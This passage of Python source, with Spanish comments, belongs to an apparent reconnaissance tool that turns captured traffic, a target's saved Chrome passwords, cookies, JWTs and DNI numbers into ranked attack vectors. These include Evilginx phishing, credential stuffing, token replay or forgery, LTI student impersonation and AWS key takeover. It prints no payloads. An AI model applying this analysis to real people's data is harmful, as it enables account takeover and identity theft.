    "/secondfactor", "/2fa", "/twofactor", "/multifactor",
    "/saml2/idp/sso", "/sso/login", "/adfs/ls",
    "/authorize/2fa", "/mfa/challenge", "/mfa/verify",
]


def _infer_mfa_presence(findings, pw_findings):
    """Infiere presencia/ausencia de MFA por dominio basándose en el tráfico capturado."""
    from collections import defaultdict
    mfa_info = {}  # domain -> {mfa_detected, mfa_absent, evidence, confidence}

    # 1. Recolectar todos los dominios con login
    login_domains = set()
    all_domains = set()
    for f in findings:
        url = f.get("url", "")
        try:
            domain = urlparse(url).netloc
        except Exception:
            continue
        if not domain:
            continue
        all_domains.add(domain)

        # Detectar flujos de login
        ftype = f.get("type", "").lower()
        flabel = f.get("value", "").lower()
        fsource = f.get("source", "").lower()

        if any(kw in url.lower() for kw in ["/login", "/auth", "/signin", "/webapps/login"]):
            login_domains.add(domain)

        # Detectar campos MFA en formularios (template variables = MFA disponible pero no activo)
        if "showmfa" in flabel or "showmfa" in url.lower() or "showmfa" in fsource:
            if domain not in mfa_info:
                mfa_info[domain] = {"mfa_detected": False, "mfa_absent": True, "evidence": [], "confidence": "media"}
            ev = f"Campo MFA en formulario es variable de template ($), no MFA activo"
            if ev not in mfa_info[domain]["evidence"]:  # deduplicar
                mfa_info[domain]["evidence"].append(ev)
            mfa_info[domain]["mfa_absent"] = True
            mfa_info[domain]["confidence"] = "alta"

    # 2. Buscar dominios MFA conocidos en el tráfico
    for f in findings:
        url = f.get("url", "")
        for mfa_domain in _MFA_DOMAINS:
            if mfa_domain in url:
                # Encontramos un dominio MFA en el tráfico → MFA presente
                for domain in login_domains:
                    if domain not in mfa_info:
                        mfa_info[domain] = {"mfa_detected": False, "mfa_absent": True, "evidence": [], "confidence": "media"}
                    mfa_info[domain]["mfa_detected"] = True
                    mfa_info[domain]["mfa_absent"] = False
                    ev = f"Proveedor MFA detectado: {mfa_domain}"
                    if ev not in mfa_info[domain]["evidence"]:
                        mfa_info[domain]["evidence"].append(ev)
                    mfa_info[domain]["confidence"] = "alta"

    # 3. Buscar URLs de challenge MFA en el tráfico
    for f in findings:
        url = f.get("url", "").lower()
        for pattern in _MFA_URL_PATTERNS:
            if pattern in url:
                try:
                    domain = urlparse(f.get("url", "")).netloc
                except Exception:
                    continue
                if domain not in mfa_info:
                    mfa_info[domain] = {"mfa_detected": False, "mfa_absent": True, "evidence": [], "confidence": "media"}
                mfa_info[domain]["mfa_detected"] = True
                mfa_info[domain]["mfa_absent"] = False
                mfa_info[domain]["evidence"].append(f"Flujo MFA detectado: {pattern} en URL")
                mfa_info[domain]["confidence"] = "alta"

    # 4. Para dominios de login sin evidencia de MFA → probablemente sin MFA
    for domain in login_domains:
        if domain not in mfa_info:
            mfa_info[domain] = {
                "mfa_detected": False,
                "mfa_absent": True,
                "evidence": [f"Login POST en {domain} sin challenge MFA subsiguiente en tráfico"],
                "confidence": "media"
            }

    return mfa_info


def _analyze_jwt(token):
    """Decodifica JWT e infiere capacidades del servicio.
    Extrae claims anidados (LTI, EvaluationKit, OAuth) y detecta
    problemas de autenticación (IsAuthenticated=false, etc.)."""
    payload = decode_jwt_payload(token)
    if not payload:
        return None

    result = {
        "token_preview": token[:50] + "..." if len(token) > 50 else token,
        "token_hash": hashlib.md5(token.encode()).hexdigest()[:12],  # Para deduplicación
        "algorithm": "",
        "issuer": "",
        "service": "",
        "capabilities": "",
        "expires": payload.get("_exp_human", "N/A"),
        "exp_status": payload.get("_exp_status", "N/A"),
        "claims": {},
        "weak_algo": False,
        "auth_issues": [],   # Problemas de autenticación detectados
        "domains": [],       # Dominios donde aparece este token (se rellena en dedup)
    }

    # Algoritmo del header
    try:
        header_b64 = token.split(".")[0]
        pad = 4 - len(header_b64) % 4
        if pad != 4:
            header_b64 += "=" * pad
        header = json.loads(base64.urlsafe_b64decode(header_b64))
        algo = header.get("alg", "unknown")
        # Limpiar algoritmos XML DSig largos
        if "xmldsig-more#" in algo:
            algo = algo.split("#")[-1]  # e.g. "hmac-sha256"
        result["algorithm"] = algo
        # Algoritmos débiles
        if algo in ("none", "HS256"):
            if any(k in payload for k in ["roles", "permissions", "scope", "sub"]):
                result["weak_algo"] = True
        elif algo == "none":
            result["weak_algo"] = True
    except Exception:
        result["algorithm"] = "unknown"

    # ── Claims de primer nivel ──
    for claim in ["sub", "aud", "iss", "roles", "scope", "permissions", "userId",
                  "courseId", "courseRole", "loginId", "fndsGroups", "siteId", "tenantId",
                  "personId", "sessionId", "projectId"]:
        if claim in payload:
            result["claims"][claim] = payload[claim]

    # ── Claims LTI (Learning Tools Interoperability) ──
    # Los JWT de Blackboard LTI ponen claims bajo namespaces IMS/Blackboard
    lti_namespaces = [
        "https://purl.imsglobal.org/spec/lti/claim",
        "https://purl.imsglobal.org/spec/lti/claims",
        "https://blackboard.com/lti/claim",
    ]
    for key, val in payload.items():
        for ns in lti_namespaces:
            if key.startswith(ns):
                short_key = key.replace(ns + "/", "").replace(ns + ":", "")
                if short_key not in result["claims"]:
                    result["claims"][f"lti_{short_key}"] = val
                break

    # LTI message type (en nested claim)
    message_type = payload.get("https://purl.imsglobal.org/spec/lti/claim/message_type", "")
    if message_type:
        result["claims"]["lti_message_type"] = message_type

    # ── Claims anidados en JSON strings (EvaluationKit, Microsoft, etc.) ──
    # EvaluationKit mete toda la identidad en un claim XML como JSON string:
    # "http://schemas.microsoft.com/ws/2008/06/identity/claims/userdata": "{...}"
    _NESTED_CLAIM_URIS = [
        "http://schemas.microsoft.com/ws/2008/06/identity/claims/userdata",
        "http://schemas.xmlsoap.org/ws/2005/05/identity/claims/",
        "userdata",
    ]
    for claim_key in list(payload.keys()):
        val = payload[claim_key]
        if not isinstance(val, str):
            continue
        for ns in _NESTED_CLAIM_URIS:
            if claim_key.startswith(ns) or claim_key == ns:
                try:
                    nested = json.loads(val)
                    if isinstance(nested, dict):
                        # Extraer claims de autenticación del JSON anidado
                        for nk, nv in nested.items():
                            result["claims"][f"nested_{nk}"] = nv
                            # Detectar problemas de autenticación
                            if nk == "IsAuthenticated" and nv is False:
                                result["auth_issues"].append(
                                    f"IsAuthenticated=false en claim anidado — identidad federada sin verificación real"
                                )
                            if nk == "AuthenticationType" and isinstance(nv, str):
                                result["auth_issues"].append(
                                    f"AuthenticationType={nv} — método de autenticación declarado, no verificado"
                                )
                            if nk == "UserId" and nv in (0, "0", None):
                                result["auth_issues"].append(
                                    f"UserId={nv} — usuario sin identidad real en el sistema receptor"
                                )
                except (json.JSONDecodeError, ValueError):
                    pass
                break

    # ── Detección directa de IsAuthenticated en top level ──
    if "IsAuthenticated" in payload:
        if payload["IsAuthenticated"] is False or payload["IsAuthenticated"] == "false":
            result["auth_issues"].append("IsAuthenticated=false — sesión sin autenticación real")

    # ── OAuth flow tokens ──
    oauth_fields = ["token_type", "grant_type", "code", "redirect_uri", "client_id", "scope"]
    for of in oauth_fields:
        if of in payload:
            result["claims"][f"oauth_{of}"] = payload[of]

    # ── one_time_session_token (LTI) ──
    otst = payload.get("https://blackboard.com/lti/claim/one_time_session_token", "")
    if otst:
        result["claims"]["lti_one_time_token"] = otst
        result["auth_issues"].append(
            "one_time_session_token presente — token de sesión temporal LTI, reusable si se intercepta"
        )

    # ── person_sourcedid (LTI identity) ──
    lis_claim = payload.get("https://purl.imsglobal.org/spec/lti/claim/lis", {})
    if isinstance(lis_claim, dict) and "person_sourcedid" in lis_claim:
        result["claims"]["lti_person_sourcedid"] = lis_claim["person_sourcedid"]

    # ── deployment_id (LTI deployment) ──
    dep_id = payload.get("https://purl.imsglobal.org/spec/lti/claim/deployment_id", "")
    if dep_id:
        result["claims"]["lti_deployment_id"] = dep_id

    # Issuer → servicio
    iss = payload.get("iss", "")
    result["issuer"] = iss
    for domain, cap in _SERVICE_CAPABILITIES.items():
        if domain in iss:
            result["service"] = cap.split(" — ")[0]
            result["capabilities"] = cap
            break

    # Si hay courseId → acceso a curso
    if "courseId" in payload:
        cid = payload["courseId"]
        if cid and cid.strip("_"):
            result["capabilities"] = (result["capabilities"] + f"; acceso a curso {cid}") if result["capabilities"] else f"Acceso a curso {cid}"

    # Si hay roles → permisos
    if "roles" in payload or "courseRole" in payload:
        role = payload.get("courseRole", payload.get("roles", ""))
        if role and role not in ("", "unprivileged", "Unknown"):
            result["capabilities"] = (result["capabilities"] + f"; rol: {role}") if result["capabilities"] else f"Rol: {role}"

    return result


def _infer_service_capabilities(url, jwt_payload=None):
    """Infiere capacidades de un servicio a partir de su URL y claims JWT."""
    caps = []
    try:
        domain = urlparse(url).netloc.lower()
    except Exception:
        return ""

    for svc_domain, cap in _SERVICE_CAPABILITIES.items():
        if svc_domain in domain:
            caps.append(cap)
            break

    # Inferencias adicionales por path
    path = urlparse(url).path.lower() if url else ""
    if "/api/v1/" in path or "/api/v2/" in path:
        caps.append("API REST accesible")
    if "/oauth2/" in path:
        caps.append("Flujo OAuth2 — posible token hijacking")
    if "/lti/" in path:
        caps.append("LTI federation — integración con LMS externo")
    if "/webapps/login" in path:
        caps.append("Login formulario — posible phishing AiTM")
    if "/s3/" in path or "s3.amazonaws.com" in domain or "blackboardcdn.com" in domain:
        caps.append("CDN/S3 — contenido accesible con URL firmada")

    return "; ".join(caps) if caps else ""


def _build_attack_vectors(findings, security_findings, storage_findings, pw_findings):
    """Motor de cruce: combina hallazgos para inferir vectores de ataque concretos."""
    from collections import defaultdict

    vectors = []
    vec_id = 0

    # ── Pre-cálculo: agrupar datos ──
    passwords = []
    emails = []
    jwts = []
    apis = []
    dnis = []
    cookies_by_domain = defaultdict(list)
    headers_by_domain = defaultdict(list)
    domains_with_login = set()

    for f in findings:
        if f.get("fp_suspect"):
            continue
        ftype = f.get("type", "").lower()
        fvalue = f.get("value", "")
        furl = f.get("url", "")
        fseverity = f.get("severity", "info")
        try:
            domain = urlparse(furl).netloc
        except Exception:
            domain = ""

        if "contraseña" in ftype or "password" in ftype:
            passwords.append(f)
        if "email" in ftype and fseverity not in ("info", "low", "bajo"):
            emails.append(f)
        if "jwt" in ftype or "bearer" in ftype:
            jwts.append(f)
        if "api key" in ftype or "aws" in ftype:
            apis.append(f)
        if "dni" in ftype or "nie" in ftype:
            dnis.append(f)

        if "/login" in furl.lower() or "/auth" in furl.lower() or "/signin" in furl.lower():
            if domain:
                domains_with_login.add(domain)

    # Cookies agrupadas por dominio (objetivo)
    for sf in storage_findings:
        sdomain = sf.get("domain", "")
        if sdomain:
            cookies_by_domain[sdomain].append(sf)

    # Headers agrupados por dominio
    for sh in security_findings:
        surl = sh.get("url", "")
        try:
            sdomain = urlparse(surl).netloc
        except Exception:
            sdomain = ""
        if sdomain:
            headers_by_domain[sdomain].append(sh)

    # ── MFA inference ──
    mfa_info = _infer_mfa_presence(findings, pw_findings)

    # ── JWT analysis con deduplicación ──
    # Mismo token aparece en múltiples dominios → agrupar como un hallazgo
    jwt_analyses = []
    jwt_by_hash = {}  # token_hash → jwt_analysis
    jwt_domains_by_hash = defaultdict(list)  # token_hash → [domains]
    jwt_findings_by_hash = defaultdict(list)  # token_hash → [findings]
    for jf in jwts:
        ja = _analyze_jwt(jf.get("value", ""))
        if ja:
            th = ja.get("token_hash", "")
            jdomain = urlparse(jf.get("url", "")).netloc
            if th in jwt_by_hash:
                # Token ya analizado — solo añadir dominio
                if jdomain and jdomain not in jwt_domains_by_hash[th]:
                    jwt_domains_by_hash[th].append(jdomain)
            else:
                jwt_by_hash[th] = ja
                jwt_domains_by_hash[th] = [jdomain] if jdomain else []
            jwt_findings_by_hash[th].append(jf)

    # Construir lista final con dominios agrupados
    for th, ja in jwt_by_hash.items():
        ja["domains"] = jwt_domains_by_hash.get(th, [])
        jwt_analyses.append(ja)

    # ── Chrome passwords por dominio ──
    pw_domains = set()
    pw_usernames = set()
    for p in (pw_findings or []):
        try:
            pw_domains.add(urlparse(p.get("url", "")).netloc)
            if p.get("username"):
                pw_usernames.add(p["username"])
        except Exception:
            pass

    # ══════════════════════════════════════════════════
    # REGLA 1: Login sin MFA — vector de phishing AiTM
    # Enfoque: qué puede explotar CUALQUIER atacante sobre la infraestructura,
    # no qué puede hacer el objetivo con sus credenciales.
    # ══════════════════════════════════════════════════
    for p in passwords:
        purl = p.get("url", "")
        try:
            pdomain = urlparse(purl).netloc
        except Exception:
            pdomain = ""

        if not pdomain:
            continue

        mfa = mfa_info.get(pdomain, {})
        mfa_absent = mfa.get("mfa_absent", False)
        mfa_evidence = mfa.get("evidence", [])

        evidence = [f"Login detectado en {pdomain} — contraseña visible en pre-submit"]
        if mfa_absent:
            evidence.extend(mfa_evidence)
            evidence.append("Sin MFA: un atacante con phishlet puede capturar sesión completa")
        else:
            evidence.append("MFA status desconocido — asumir ausente hasta confirmación")

        cap = _infer_service_capabilities(purl)
        if not cap:
            for svc_domain, svc_cap in _SERVICE_CAPABILITIES.items():
                if svc_domain in pdomain:
                    cap = svc_cap
                    break

        vec_id += 1
        vectors.append({
            "id": f"AS-{vec_id:03d}",
            "severity": "CRITICO" if mfa_absent else "ALTO",
            "title": f"Phishing AiTM contra {pdomain} ({'sin MFA' if mfa_absent else 'MFA desconocido'})",
            "vectors": [pdomain],
            "evidence": evidence,
            "capability": (cap or "Acceso completo a la plataforma") + " — el atacante obtiene sesión de víctima via proxy CDP o MitM",
            "requirement": "Phishlet + Evilginx/PUCK — interceptación de login en tiempo real",
            "confidence": "alta" if mfa_absent else "media",
            "finding_indices": [findings.index(p)] if p in findings else [],
        })

    # ══════════════════════════════════════════════════
    # REGLA 2: Superficie de credential stuffing
    # Enfoque: cuántos servicios son vulnerables a este tipo de ataque,
    # no la contraseña del objetivo concreto.
    # ══════════════════════════════════════════════════
    if passwords and pw_findings and len(pw_findings) > 3:
        # Contar servicios con login sin MFA — superficie explotable
        svc_names = set()
        no_mfa_pws = 0
        for p in pw_findings:
            purl = p.get("url", "")
            matched = False
            for svc_domain, svc_cap in _SERVICE_CAPABILITIES.items():
                if svc_domain in purl:
                    svc_names.add(svc_cap.split(" — ")[0])
                    matched = True
                    break
            if not matched:
                try:
                    d = urlparse(purl).netloc
                    parts = d.split(".")
                    if len(parts) >= 3:
                        svc_names.add(parts[-2].capitalize() if parts[-2] not in ("com", "es", "net", "org") else parts[0])
                    elif len(parts) == 2:
                        svc_names.add(parts[0].capitalize())
                except Exception:
                    pass

        vec_id += 1
        vectors.append({
            "id": f"AS-{vec_id:03d}",
            "severity": "CRITICO",
            "title": f"Superficie de credential stuffing ({len(pw_findings)} cuentas, {len(svc_names)} servicios)",
            "vectors": list(svc_names)[:8],
            "evidence": [
                f"{len(pw_findings)} cuentas Chrome expuestas con usernames",
                f"Contraseña reutilizada detectada en tráfico",
                f"Servicios afectados: {', '.join(list(svc_names)[:5])}",
                "La mayoría de servicios detectados no tienen MFA",
            ],
            "capability": "Un atacante con una contraseña filtrada puede probarla contra todos los servicios detectados — la reutilización de contraseñas amplifica el impacto de cualquier brecha",
            "requirement": "Probar contraseña+variantes contra servicios detectados (automatizable con herramientas de credential stuffing)",
            "confidence": "alta",
            "finding_indices": [findings.index(passwords[0])] if passwords[0] in findings else [],
        })

    # ══════════════════════════════════════════════════
    # REGLA 3: Superficie de identidad digital
    # Enfoque: qué datos de identidad están expuestos en la infraestructura
    # que un atacante puede recopilar y combinar.
    # ══════════════════════════════════════════════════
    if dnis and passwords and emails:
        dni_val = dnis[0].get("value", "")
        vec_id += 1
        vectors.append({
            "id": f"AS-{vec_id:03d}",
            "severity": "CRITICO",
            "title": "Superficie de identidad digital expuesta (DNI + credenciales + email)",
            "vectors": ["Infraestructura del LMS y servicios federados"],
            "evidence": [
                f"DNI/NIE expuesto en tráfico ({len(dnis)} hallazgo(s)) — la infraestructura lo expone sin cifrar",
                "Contraseña visible en pre-submit del formulario de login",
                f"Email institucional expuesto en LMS traffic",
                "Triángulo completo: identidad + autenticación + contacto — todo visible en la red",
            ],
            "capability": "La infraestructura expone todos los datos necesarios para suplantación de identidad — cualquier atacante con acceso al tráfico puede recopilarlos",
            "requirement": "Acceso al tráfico CDP (ARGOS) o posición MitM (Evilginx/PUCK) — lo que ARGOS ya captura",
            "confidence": "alta",
            "finding_indices": [findings.index(dnis[0]), findings.index(passwords[0])] if dnis[0] in findings and passwords[0] in findings else [],
        })

    # ══════════════════════════════════════════════════
    # REGLA 4: JWT con acceso a servicio (vectores de infraestructura)
    # ══════════════════════════════════════════════════
    # Los JWT revelan qué servicios son accesibles y con qué permisos.
    # El vector es lo que CUALQUIER atacante puede hacer si intercepta/replay
    # estos tokens — no lo que el objetivo puede hacer con sus credenciales.
    seen_jwt_services = set()
    for ja in jwt_analyses:
        svc = ja.get("service", "") or ja.get("capabilities", "")
        if svc and svc not in seen_jwt_services:
            seen_jwt_services.add(svc)
            claims_str = "; ".join(f"{k}={v}" for k, v in list(ja.get("claims", {}).items())[:8]) if ja.get("claims") else ""

            # Dominios donde aparece este token (deduplicado)
            jwt_domains = ja.get("domains", [])
            jdomain = jwt_domains[0] if jwt_domains else ""

            cap = ja.get("capabilities", "")
            if not cap:
                cap = _infer_service_capabilities(jdomain if jdomain else "")

            evidence = [
                f"JWT {ja.get('algorithm', '')} — {claims_str[:120]}",
            ]
            # Mostrar dominios afectados si el token aparece en múltiples
            if len(jwt_domains) > 1:
                evidence.append(f"Token replicado en {len(jwt_domains)} dominios: {', '.join(jwt_domains[:5])}")

            if ja.get("weak_algo"):
                evidence.append(f"Algoritmo {ja.get('algorithm', '')} — susceptible a forgery si la clave es débil")
            if ja.get("exp_status") and "EXPIRADO" in ja.get("exp_status", ""):
                evidence.append(f"Token {ja.get('exp_status', '')}")
            elif ja.get("exp_status"):
                evidence.append(f"Token {ja.get('exp_status', '')}")
            # Auth issues del JWT (LTI bypass, etc.)
            for issue in ja.get("auth_issues", []):
                evidence.append(issue)

            mfa = mfa_info.get(jdomain, {})
            if mfa.get("mfa_absent"):
                evidence.append("Servicio sin MFA detectado")

            vec_id += 1
            vectors.append({
                "id": f"AS-{vec_id:03d}",
                "severity": "ALTO" if not ja.get("weak_algo") else "CRITICO",
                "title": f"Acceso API via JWT ({svc or jdomain})",
                "vectors": jwt_domains[:5] if jwt_domains else [jdomain] if jdomain else [],
                "evidence": evidence,
                "capability": cap or "Acceso al servicio autenticado — cualquier atacante que intercepte este token puede acceder",
                "requirement": "Replay del token si no ha expirado" + (" o forjar si HS256 débil" if ja.get("weak_algo") else ""),
                "confidence": "media" if "EXPIRADO" in ja.get("exp_status", "") else "alta",
                "finding_indices": [],
            })

    # ══════════════════════════════════════════════════
    # REGLA 5: XSS → robo de sesión (CSP ausente + cookie sin HttpOnly)
    # REGLA 6: XSS → keylogging (CSP ausente + cookie CON HttpOnly)
    # ══════════════════════════════════════════════════
    for domain, sh_list in headers_by_domain.items():
        missing = {sh.get("header", "") for sh in sh_list if sh.get("type") == "missing_header"}
        weak = {sh.get("header", "") for sh in sh_list if sh.get("type") == "weak_header"}

        if "content-security-policy" not in missing and "content-security-policy" not in weak:
            continue  # CSP presente, no hay vector XSS

        # Buscar cookies de sesión de este dominio (con matching de subdominios)
        domain_cookies = []
        for cd, cookies in cookies_by_domain.items():
            cd_clean = cd.lstrip(".")
            d_clean = domain.lstrip(".")
            if d_clean == cd_clean or d_clean.endswith("." + cd_clean) or cd_clean.endswith("." + d_clean):
                domain_cookies.extend(cookies)

        session_no_httponly = [c for c in domain_cookies
                               if c.get("cookie_criticality") == "CRITICO" and not c.get("httpOnly")]
        session_with_httponly = [c for c in domain_cookies
                                if c.get("cookie_criticality") in ("ALTO", "MEDIO") and c.get("httpOnly")]

        if session_no_httponly:
            vec_id += 1
            vectors.append({
                "id": f"AS-{vec_id:03d}",
                "severity": "ALTO",
                "title": f"XSS → robo de sesión completo en {domain}",
                "vectors": [domain],
                "evidence": [
                    "CSP ausente o débil (unsafe-inline/eval)",
                    f"{len(session_no_httponly)} cookie(s) de sesión SIN HttpOnly",
                    "XSS puede robar cookies directamente via document.cookie",
                ],
                "capability": "Secuestro completo de sesión — acceso como el usuario víctima",
                "requirement": "XSS reflejado o almacenado en el dominio",
                "confidence": "alta",
                "finding_indices": [],
            })
        elif session_with_httponly:
            vec_id += 1
            vectors.append({
                "id": f"AS-{vec_id:03d}",
                "severity": "MEDIO",
                "title": f"XSS → keylogging en {domain}",
                "vectors": [domain],
                "evidence": [
                    "CSP ausente o débil (unsafe-inline/eval)",
                    f"{len(session_with_httponly)} cookie(s) de sesión CON HttpOnly (no robables por JS)",
                    "Pero XSS puede keyloggear credenciales en formularios",
                ],
                "capability": "Captura de credenciales introducidas — no robo de cookie pero sí de contraseñas",
                "requirement": "XSS reflejado o almacenado en el dominio",
                "confidence": "alta",
                "finding_indices": [],
            })

    # ══════════════════════════════════════════════════
    # REGLA 7: SSL stripping (HSTS ausente + cookie sin Secure)
    # ══════════════════════════════════════════════════
    for domain, sh_list in headers_by_domain.items():
        missing = {sh.get("header", "") for sh in sh_list if sh.get("type") == "missing_header"}
        if "strict-transport-security" not in missing:
            continue

        insecure_cookies = []
        for cd, cookies in cookies_by_domain.items():
            cd_clean = cd.lstrip(".")
            d_clean = domain.lstrip(".")
            if d_clean == cd_clean or d_clean.endswith("." + cd_clean) or cd_clean.endswith("." + d_clean):
                insecure_cookies.extend(c for c in cookies if not c.get("secure"))
        if insecure_cookies:
            vec_id += 1
            vectors.append({
                "id": f"AS-{vec_id:03d}",
                "severity": "MEDIO",
                "title": f"SSL stripping en {domain}",
                "vectors": [domain],
                "evidence": [
                    "HSTS ausente — navegador permite downgrade HTTPS→HTTP",
                    f"{len(insecure_cookies)} cookie(s) sin flag Secure",
                    "Atacante en WiFi puede degradar conexión y robar cookies",
                ],
                "capability": "Captura de cookies de sesión en red WiFi compartida",
                "requirement": "Posición MitM con Evilginx/PUCK — ARGOS detecta la condición (HSTS ausente + cookies sin Secure), no ejecuta el ataque",
                "confidence": "media",
                "finding_indices": [],
            })

    # ══════════════════════════════════════════════════
    # REGLA 9: AWS key + URLs S3 (cloud takeover)
    # ══════════════════════════════════════════════════
    aws_keys = [f for f in apis if "aws" in f.get("type", "").lower() or "ASIA" in f.get("value", "")]
    s3_urls = [f for f in findings if "s3" in f.get("url", "").lower() or "blackboardcdn" in f.get("url", "").lower()]

    if aws_keys:
        key_val = aws_keys[0].get("value", "")
        key_type = "temporal (STS)" if key_val.startswith("ASIA") else "permanente"
        evidence = [f"AWS Access Key {key_type}: {key_val[:20]}..."]
        if s3_urls:
            evidence.append(f"{len(s3_urls)} URL(s) S3/CDN en tráfico — posible acceso a contenido")
        if key_val.startswith("ASIA"):
            evidence.append("Key temporal (prefijo ASIA) — expira en horas, pero da acceso completo mientras dure")

        vec_id += 1
        vectors.append({
            "id": f"AS-{vec_id:03d}",
            "severity": "ALTO" if not key_val.startswith("ASIA") else "MEDIO",
            "title": f"Cloud takeover via AWS key ({key_type})",
            "vectors": ["AWS"],
            "evidence": evidence,
            "capability": "Acceso a infraestructura cloud — S3 buckets, EC2, Lambda, IAM",
            "requirement": "AWS CLI con la key capturada",
            "confidence": "alta" if not key_val.startswith("ASIA") else "media",
            "finding_indices": [findings.index(aws_keys[0])] if aws_keys[0] in findings else [],
        })

    # ══════════════════════════════════════════════════
    # REGLA 14: LTI federation sin validación de contexto
    # ══════════════════════════════════════════════════
    # Detectar JWTs donde la identidad se federó pero el sistema receptor
    # no autenticó al usuario (IsAuthenticated=false, UserId=0, etc.)
    # Esto es un fallo de INFRAESTRUCTURA: cualquier atacante puede forjar
    # el contexto LTI para impersonar estudiantes en evaluaciones.
    lti_bypass_tokens = []
    for ja in jwt_analyses:
        auth_issues = ja.get("auth_issues", [])
        claims = ja.get("claims", {})
        # Detectar IsAuthenticated=false (top level o nested)
        has_bypass = False
        for issue in auth_issues:
            if "IsAuthenticated=false" in issue or "UserId=0" in issue or "UserId=None" in issue:
                has_bypass = True
                break
        # También detectar LTI message type con claims de identidad
        has_lti_identity = (
            "lti_person_sourcedid" in claims
            or "lti_one_time_token" in claims
            or "lti_message_type" in claims
        )
        if has_bypass or (has_lti_identity and auth_issues):
            lti_bypass_tokens.append(ja)

    if lti_bypass_tokens:
        all_lti_domains = []
        all_lti_evidence = []
        for ja in lti_bypass_tokens:
            domains = ja.get("domains", [])
            all_lti_domains.extend(domains)
            for issue in ja.get("auth_issues", []):
                if issue not in all_lti_evidence:
                    all_lti_evidence.append(issue)
            # Claims de identidad LTI expuestos
            claims = ja.get("claims", {})
            identity_claims = {k: v for k, v in claims.items() if k.startswith("lti_") or k.startswith("nested_")}
            if identity_claims:
                identity_str = "; ".join(f"{k}={v}" for k, v in list(identity_claims.items())[:6])
                all_lti_evidence.append(f"Claims de identidad expuestos: {identity_str}")
            svc = ja.get("service", "")
            if svc:
                all_lti_evidence.append(f"Servicio: {svc}")

        vec_id += 1
        vectors.append({
            "id": f"AS-{vec_id:03d}",
            "severity": "ALTO",
            "title": "Federación LTI sin autenticación real — impersonación posible",
            "vectors": list(dict.fromkeys(all_lti_domains))[:5],
            "evidence": all_lti_evidence[:8],
            "capability": "Cualquier atacante puede forjar un contexto LTI para impersonar estudiantes en evaluaciones — el sistema receptor acepta identidad sin verificarla",
            "requirement": "Conocer los claims LTI esperados (deployment_id, resource_link_id) — no requiere credenciales del objetivo",
            "confidence": "alta",
            "finding_indices": [],
        })

    # ══════════════════════════════════════════════════
    # REGLA 13: Superficie de phishing amplia (múltiples servicios sin MFA)
    # ══════════════════════════════════════════════════
    no_mfa_domains = [d for d, info in mfa_info.items() if info.get("mfa_absent") and d in domains_with_login]
    if len(no_mfa_domains) >= 2:
        vec_id += 1
        vectors.append({
            "id": f"AS-{vec_id:03d}",
            "severity": "ALTO",
            "title": f"Superficie de phishing amplia ({len(no_mfa_domains)} servicios sin MFA)",
            "vectors": no_mfa_domains[:5],
            "evidence": [
                f"{len(no_mfa_domains)} servicios con login detectado sin MFA",
            ] + [f"Sin MFA: {d}" for d in no_mfa_domains[:3]],
            "capability": "Múltiples vectores de phishing sin barrera de segundo factor",
            "requirement": "Campaña de phishing selectiva",
            "confidence": "media",
            "finding_indices": [],
        })

    # ── Deduplicar por título ──
    seen_titles = set()
    deduped = []
    for v in vectors:
        if v["title"] not in seen_titles:
            seen_titles.add(v["title"])
            deduped.append(v)
    vectors = deduped

    # ── Ordenar por severidad ──
    severity_order = {"CRITICO": 0, "ALTO": 1, "MEDIO": 2, "BAJO": 3}
    vectors.sort(key=lambda v: severity_order.get(v["severity"], 4))

    return vectors, mfa_info, jwt_analyses


def generate_attack_surface(findings, security_findings, storage_findings, pw_findings, session_dir=None):
    """Genera la sección 4 de analysis.txt: SUPERFICIE DE ATAQUE."""
    lines = []
    w = lines.append
    ts = datetime.now().strftime("%Y-%m-%d %H:%M")

    # Filtrar cookies de tráfico (ya analizadas en storage_findings)
    _trf_cookie = "Cookie de sesión"
    findings_clean = [f for f in findings if f.get("type") != _trf_cookie and not f.get("fp_suspect")]

    if not findings_clean and not security_findings and not storage_findings:
        content = "\n\n4. SUPERFICIE DE ATAQUE — Vectores explotables\n" + "=" * 60 + "\n\n  Sin datos suficientes para generar superficie de ataque.\n"
        for path in [OUTPUT_DIR / "analysis.txt"]:
            if path.exists():
                with open(path, "a", encoding="utf-8") as f:
                    f.write(content)
        if session_dir:
            sp = session_dir / "analysis.txt"
            if sp.exists():
                with open(sp, "a", encoding="utf-8") as f:
                    f.write(content)
        return

    vectors, mfa_info, jwt_analyses = _build_attack_vectors(
        findings_clean, security_findings, storage_findings, pw_findings
    )

    w("")
    w("4. SUPERFICIE DE ATAQUE — Vectores explotables")
    w("=" * 60)
    w("Qué puede explotar CUALQUIER atacante sobre la infraestructura detectada.")
    w("No se listan los datos del objetivo — se listan las vulnerabilidades estructurales.")
    w("")

    if not vectors:
        w("  No se detectaron vectores de ataque combinados significativos.")
        w("  Los hallazgos individuales se analizan en las secciones anteriores.")
    else:
        for v in vectors:
            w(f"  [{v['severity']}] {v['title']}")
            if v.get("vectors"):
                w(f"  Vectores: {', '.join(v['vectors'][:5])}")
            w(f"  Evidencia:")
            for ev in v["evidence"]:
                w(f"    - {ev}")
            w(f"  Capacidad: {v['capability']}")
            w(f"  Requisito: {v['requirement']}")
            w(f"  Confianza: {v['confidence']}")
            w("")

    # ── MFA inference summary ──
    if mfa_info:
        w("")
        w("  MFA por dominio:")
        for domain, info in sorted(mfa_info.items()):
            status = "AUSENTE" if info.get("mfa_absent") else ("DETECTADO" if info.get("mfa_detected") else "DESCONOCIDO")
            w(f"    {domain}: MFA {status} (confianza: {info.get('confidence', 'baja')})")
            for ev in info.get("evidence", []):
                w(f"      → {ev}")

    # ── JWT analysis summary ──
    if jwt_analyses:
        w("")
        w("  JWT analizados (deduplicados):")
        for ja in jwt_analyses[:10]:  # Limitar a 10 más relevantes
            domains_str = ""
            if ja.get("domains") and len(ja["domains"]) > 1:
                domains_str = f" ({len(ja['domains'])} dominios)"
            elif ja.get("domains"):
                domains_str = f" [{ja['domains'][0]}]"
            w(f"    {ja.get('algorithm', '?')} → {ja.get('service', 'desconocido')}{domains_str}")
            if ja.get("capabilities"):
                w(f"      Capacidad: {ja['capabilities'][:120]}")
            w(f"      Expiración: {ja.get('exp_status', 'N/A')}")
            if ja.get("weak_algo"):
                w(f"      ⚠ Algoritmo débil ({ja['algorithm']}) — susceptible a forgery")
            # Auth issues (LTI bypass, unauthenticated tokens, etc.)
            for issue in ja.get("auth_issues", []):
                w(f"      ⚠ {issue}")
            if ja.get("domains") and len(ja["domains"]) > 1:
                w(f"      Dominios: {', '.join(ja['domains'][:5])}")

    content = "\n".join(lines)

    # Añadir al analysis.txt existente
    for path in [OUTPUT_DIR / "analysis.txt"] + ([session_dir / "analysis.txt"] if session_dir else []):
        if path.exists():
